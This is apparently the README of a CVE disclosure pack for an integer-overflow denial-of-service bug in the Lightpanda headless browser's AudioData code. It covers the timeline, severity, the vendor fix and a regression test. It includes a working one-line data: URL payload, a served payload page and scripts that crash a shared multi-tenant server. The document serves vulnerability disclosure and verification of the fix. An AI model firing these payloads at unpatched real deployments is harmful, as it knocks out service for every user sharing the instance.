# lightpanda-cve — LP-AUDIO-01 proof pack

CVE submission pack for a confirmed remote denial-of-service (out-of-bounds
read) in [lightpanda-io/browser](https://github.com/lightpanda-io/browser),
the Lightpanda headless browser. Reproduced on a release build
(`-Doptimize=fast`) of commit `af083c8f0e17c7bb5ce65f5a93c4b2dafbbf0242`
(v1.1.0-dev.13208, 2026-12-13).

## Contents

- [Timeline](#timeline)
- [Vulnerability](#vulnerability)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven](#what-is-proven)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Evidence](#evidence)
- [License](#license)

## Timeline

Chronological index of the engagement; each row links the proof artifact or the
report section it produced.

| UTC | Event | Proof |
|---|---|---|
| 2026-12-13T17:02:33Z | Release build (`mode: fast`): payload page kills the process, `rc=139`, `address: 0xfffffffdffffffff` (3/3 runs) | [release_segv](evidence/release_segv.txt) · [repeat](evidence/crash_repeat.txt) |
| 2026-12-13T17:02:38Z | Debug build aborts inside the same expression: `reason: integer overflow`, `AudioData.zig:92` | [panic](evidence/debug_overflow_panic.txt) |
| 2026-12-13T17:02:58Z | `lightpanda serve` + CDP: one `Page.navigate` kills the shared server; `/json/version` refused afterwards | [transcript](evidence/cdp_dos_transcript.txt) · [server log](evidence/serve_crash.log) · [probe](evidence/after_crash_probe.txt) |
| 2026-12-13T17:49:01Z | Re-verification sweep: sources, PoC sizes, 16-row matrix, shared-server kill, all digests, GPG — `ALL CHECKS PASSED` | [verify_sweep.txt](evidence/verify_sweep.txt) |
| 2026-12-13T17:49:58Z | Proof hardening addendum: deterministic fault model, independent rebuild (20/20 crashes), serverless `data:` PoC | report §6 |
| 2026-12-13T18:12:04Z | Review response: affected range `1.0.2`+ (`d800f768a`), nightly `7fb792dac` crash, per-deployment CVSS, patched build `e231d1d4…`, regression test | [patched_build](evidence/hardening/patched_build.txt) · [nightly](evidence/hardening/nightly_binaries.txt) · [range](cve-submission/range-verification.txt) |
| 2026-12-13T18:13:16Z | Signed manifest (35 files), public proof pack published (vendor advisory still unsent) | [SHA256SUMS](evidence/SHA256SUMS.txt) · [signature](evidence/SHA256SUMS.txt.asc) |
| 2026-12-13T18:31:00Z | Review corrections: every `copyTo` start term checked, 6-case regression, public/private status reconciled, OpenTimestamps anchor (4 calendars, pending Bitcoin confirmation) | [patched_build](evidence/hardening/patched_build.txt) · [VERIFY](priority-anchors/VERIFY.md) · [OTS](priority-anchors/anchor.txt.ots) |
| 2026-12-13T18:35:49Z | Vendor notified: report emailed to `security@lightpanda.io` from `teycir@protonmail.com`; message-id `<9ltf5sgHgQCjXMaH…@protonmail.com>` | [sent email](disclosure/sent/2026-12-13_183549Z_lightpanda-security.eml) · [contact log](disclosure/contact-log.md) |
| 2026-12-13T18:43:00Z | Submitted to VulnCheck (CNA); request ID `236dff0e-2aaa-4cf3-bf4d-996f16cbbff2`; VulnCheck coordinates disclosure | [submission](submission/vulncheck/timeline.md) |
| 2026-12-14T22:28:14Z | Upstream fix merged: [PR #5149](https://github.com/lightpanda-io/browser/pull/5149) (`15635f455a`) adds `byteSize()` with `std.math.mul` in `AudioData.zig` | [PR #5149](https://github.com/lightpanda-io/browser/pull/5149) |
| 2026-12-16T11:24:37Z | Upstream `1.0.10-rc1` (`eced51f07`) published (106 commits ahead of PR #5149); vendor confirmed fix on nightly, `1.0.10` & advisory pending | [1.0.10-rc1](https://github.com/lightpanda-io/browser/releases/tag/1.0.10-rc1) |
| 2026-12-16T14:22:00Z | Fix independently verified on `1.0.10-rc1.13365+eced51f07` (`4786e80e…`): `regression/audio_overflow_test.sh` `PASS` (`rc=0`) + edge-case sweep | [regression](regression/audio_overflow_test.sh) |
| 2026-12-18T00:00:00Z | CVE-2026-155919 assigned by VulnCheck (CNA); record published at cve.org | [CVE-2026-155919](https://www.cve.org/CVERecord?id=CVE-2026-155919) · [advisory.json](advisory.json) |

## Vulnerability

| ID | CVE | Vulnerability | Severity | CVSS 3.1 | Status |
|---|---|---|---|---|---|
| LP-AUDIO-01 | CVE-2026-155919 | Integer overflow in `AudioData` length validation → out-of-bounds read → remote process/server crash | High | 7.5 `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` | Fixed upstream in [PR #5149](https://github.com/lightpanda-io/browser/pull/5149); verified on `1.0.10-rc1`; awaiting `1.0.10` & vendor advisory |

## The bug, simply

`new AudioData({...})` takes a frame count and a channel count from the page
and multiplies them to size the input buffer. The multiply wraps: two huge
counts with a 4-byte sample format produce a required length of zero, so an
empty buffer is accepted. The object then claims billions of samples but has
none, and `copyTo()` computes a source offset from the huge counts and reads
outside the buffer — a crash. A page that does this kills the browser, and on
a shared `serve` instance it kills every other session too.

## Attack path

```text
attacker-controlled HTML
  -> new AudioData({format:'f32-planar', numberOfFrames:2^31, numberOfChannels:2^31,
                    data:new ArrayBuffer(0)})        # total_size wraps to 0, accepted
  -> copyTo(new ArrayBuffer(4), {planeIndex:2^31-1, frameCount:1})
       start = (2^31-1)*2^31*4 = 2^64-2^33            # pointer wraps to data_ptr - 8 GiB
  -> SIGSEGV                                            # fetch: rc 139; serve: all sessions drop
```

## Affected

- Commit `af083c8f0e17c7bb5ce65f5a93c4b2dafbbf0242` (`v1.1.0-dev.13208`).
- Default release builds: `make build` (`-Doptimize=fast`). Debug builds abort
  with an integer-overflow panic (also a crash).
- Tested on Linux x86_64 only.

## Severity

CVSS 3.1 7.5 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H`.
Availability only: the fault address is `data_ptr - 2^33` (unmapped); no
confidentiality or integrity impact was demonstrated. In `serve` mode the whole
shared CDP server dies, so the availability impact covers all tenants.

## What is proven

- Wrapped length accepted: `ACCEPTED frames=2147483648 ch=2147483648 ... allocPlaneMax=4`
  ([accept_state](evidence/accept_state.txt)).
- Release-build crash, deterministic: `rc=139` 3/3, same fault address
  ([release_segv](evidence/release_segv.txt), [repeat](evidence/crash_repeat.txt)).
- Debug-build root cause: `reason: integer overflow` at `AudioData.zig:92`
  ([panic](evidence/debug_overflow_panic.txt)).
- Shared-server DoS over CDP ([transcript](evidence/cdp_dos_transcript.txt),
  [server log](evidence/serve_crash.log), [post-crash probe](evidence/after_crash_probe.txt)).
- Not proven: memory disclosure or code execution. The wrapped read address is
  unmapped; see §5.3 of the report.

## Repo layout

| Path | Contents |
|---|---|
| `advisory.json` | Machine-readable advisory |
| `AGENTS.md` | Agent entry point |
| `PRIORITY.md` | Authorship / disclosure record |
| `cve-submission/` | Paste-ready advisory, narrative, cost analysis, range verification, manifest, full report, PoCs |
| `evidence/` | Verbatim crash/DoS transcripts, source excerpt, binary info |
| `pocs/` | Payload page, accepted-state control, CDP client |
| `disclosure/` | Contact log and sent/received mail |
| `priority-anchors/` | Archive anchors for first-disclosure timing |
| `submission/` | CNA submission drafts |

## Reproduce

```sh
# build (release-fast, safety checks off — the shipped configuration)
export PATH=~/.local/zig/zig-x86_64-linux-0.17.0:$PATH
cd audit/browser && zig build -Doptimize=fast -p /tmp/lp-fast

# serve the payload
cd ~/Repos/lightpanda-cve/pocs && python3 -m http.server 8099

/tmp/lp-fast/bin/lightpanda fetch --dump html --terminate-ms 8000 \
  http://127.0.0.1:8099/audiocrash.html
# -> Lightpanda fatal signal: SEGV (11), address: 0xfffffffdffffffff, rc 139
```

## Fastest reproduction (no server, no setup)

Pageless PoC as a `data:` URL (`pocs/minimal.txt`), one command:

```
lightpanda fetch --dump html 'data:text/html,<script>new AudioData({format:"f32-planar",sampleRate:8000,numberOfFrames:2147483648,numberOfChannels:2147483648,timestamp:0,data:new ArrayBuffer(0)}).copyTo(new ArrayBuffer(4),{planeIndex:2147483647,frameCount:1})</script>'
```

Expect a crash log ending in `address: 0xfffffffdffffffff` and shell exit
`139`. Drop the `.copyTo(...)` call and the same constructor exits 0 - that
control separates the overflow from the crash.

Automated assertions (3 crash runs, 2 controls, exit code checked):

```
./reproduce.sh /path/to/lightpanda
```

`./reproduce.sh` returns 0 only when every expectation holds. Full sweep
(sources, binary hash, matrix, shared server, checksums, signature):
`./verify_sweep.sh /path/to/lightpanda`.

## Hardening (deterministic proof)

The crash is not a flaky heap effect; the fault address is fully predicted by
the wrapped arithmetic. With `data` an empty `ArrayBuffer`, Lightpanda stores
the V8 sentinel `0xffffffffffffffff` as the buffer pointer (`self._data.ptr`),
so the copy source is:

```
addr = (0xffffffffffffffff + (planeIndex * 2^31 + frameOffset) * 4) mod 2^64
```

| plane / offset | predicted addr | observed (5/5 and 10/10 runs) |
|---|---|---|
| 2147483647 / 0 | `0xfffffffdffffffff` | `0xfffffffdffffffff` |
| 0 / 0 | `0xffffffffffffffff` | `0xffffffffffffffff` |
| 1 / 0 | `0x1ffffffff` | `0x1ffffffff` |
| 0 / 2 | `0x7` | `0x7` |

Controls in the same matrix: sane 1-frame `AudioData` copies successfully;
`frames=0` and `frames=2^31, channels=2^30` are rejected with `TypeError`;
the overflow constructor without `copyTo` is accepted and exits 0.

`gdb` on the release build stops in `__memcpy_avx_unaligned_erms` called from
`AudioData.zig:268`, with `self._data.ptr = 0xffffffffffffffff`,
`self._data.len = 0`, `byte_length = 4`, `rsi == si_addr == 0xfffffffdffffffff`.

`serve` mode, 3 restart cycles: while a second, idle CDP session is attached,
the attacker page drops both sockets, the process exits with SIGSEGV, and
`/json/version` is unreachable. Server RSS stays around 25 MB, so this is a
memory-safety fault, not OOM.

An independent worktree build of the same commit
(`/tmp/lp-hard`, sha256 `bf475f5ac9867c3abb5c59771e554ba141c0de2b06665f4269f8bc972c48be18`,
version `1.1.0-dev.13208+af083c8f0`) reproduces 20/20 crashes with the same
addresses. Binary hashes differ from the original build only because the build
root path is embedded in DWARF.

Reproduce all of it:

```
./reproduce.sh /tmp/lp-fast/bin/lightpanda
hardening/run_matrix.sh /tmp/lp-fast/bin/lightpanda 10   # self-verifying, exits 1 on any deviation
python3 hardening/serve_multitenant.py /tmp/lp-fast/bin/lightpanda 9333 3
gdb -q -batch -x hardening/gdb.cmd /tmp/lp-fast/bin/lightpanda
```

Transcripts: `evidence/hardening/`. A plane-0 copy was also attempted as a
potential heap-read primitive; it faults at the sentinel (`0xffffffffffffffff`)
before any readable memory, so the finding remains availability-only.

## Report metadata

Full report: [`cve-submission/report_20261213_170229.md`](cve-submission/report_20261213_170229.md)
(timestamped 2026-12-13T17:02:29Z, status FINAL).

## Disclosure status

- Public proof pack: 2026-12-13T18:13:16Z (this repository, tag `v1`).
- Vendor notified: 2026-12-13T18:35:49Z — email to `security@lightpanda.io`
  (upstream `SECURITY.md`), archived verbatim as
  [`disclosure/sent/2026-12-13_183549Z_lightpanda-security.eml`](disclosure/sent/2026-12-13_183549Z_lightpanda-security.eml).
  Message-ID `<9ltf5sgHgQCjXMaH_4g7BHfmyUcFT_2BS1aOSW_bA4ud88c4BKA-zJ_V201epcXY-6u9A5g37eCpRvet-v_ecQyycp4_kYiPQqBeYly9vlk=@protonmail.com>`.
- Order: public release preceded vendor notification; stated as such, no embargo requested.
- Vendor response & fix: Lightpanda merged [PR #5149](https://github.com/lightpanda-io/browser/pull/5149) (`15635f455a`, 2026-12-14T22:28:14Z) and notified the reporter that the fix is in nightly and will ship in `1.0.10` with a security advisory. Verified independently on `1.0.10-rc1` (2026-12-16).
- CVE assigned: CVE-2026-155919 by VulnCheck (CNA), request `236dff0e-2aaa-4cf3-bf4d-996f16cbbff2`; record published at https://www.cve.org/CVERecord?id=CVE-2026-155919 (2026-12-18).

## Evidence

`evidence/SHA256SUMS.txt` pins every artifact; verify from the repository root
with `sha256sum -c evidence/SHA256SUMS.txt`.

## License

MIT — see [LICENSE](LICENSE).

## Affected range

Introduced in `d800f768a` (2026-10-16, "webapi: webcodecs"). Confirmed in every
release tag from `1.0.2` through `1.0.9-rc1` (and `1.0.9`), `main` (`af083c8f0`),
and nightly `1.1.0-nightly.13191+7fb792dac` (sha256 `3d7ea1b0…`).
Fixed upstream in [PR #5149](https://github.com/lightpanda-io/browser/pull/5149)
(`15635f455a95a82c79f848550a4d792ca52351d8`, merged 2026-12-14T22:28:14Z) and
verified on `1.0.10-rc1.13365+eced51f07` (sha256 `4786e80e…`, published
2026-12-16T11:24:37Z).
Details: `cve-submission/range-verification.txt`.

## Fix and regression test

`cve-submission/advisory.md` carries the minimal diff: `std.math.mul` for both
constructor factors plus a pre-`@memcpy` bounds check. Patched build from
`af083c8f0` (`e231d1d4…`) passes:

```
./regression/audio_overflow_test.sh <lightpanda-binary>
# patched:   RESULT:overflow:TypeError|bigprod:TypeError|zero:TypeError|sane:OK -> PASS
# vulnerable: process dies (SIGSEGV rc=139) -> FAIL
```

`evidence/hardening/patched_build.txt` and `nightly_binaries.txt` hold the
transcripts.

Upstream verification (2026-12-16): [PR #5149](https://github.com/lightpanda-io/browser/pull/5149)
extracts `byteSize(format, frames, channels)` using `std.math.mul(u64, @as(u64, frames) * channels, format.bytesPerSample())`
in `AudioData.zig` (`init` and `structuredDeserialize`), returning `error.TypeError` /
`error.DataClone` on overflow, and propagates `try writer.writeBytes(self._data)`
in `structuredSerialize`. Tested against `lightpanda-x86_64-linux` from
`1.0.10-rc1` (`1.0.10-rc1.13365+eced51f07`, sha256
`4786e80e01598143396d7e001dc4eeb4fb5f37cd4c1e725f7a7b23b03e3e73c5`):
`./regression/audio_overflow_test.sh` passes (`RESULT:overflow:TypeError|bigprod:TypeError|zero:TypeError|small:RangeError|plane:RangeError|sane:OK`, `RC=0`),
and an edge-case sweep covering `f32-planar`, `f32`, `s32-planar`, `s16-planar`
(`(2^32-1)^2`), `u8` (`(2^32-1)^2`), `64`-byte buffer, `allocationSize`, and
`structuredClone` returns `TypeError` for all overflow cases and `OK` for valid calls.
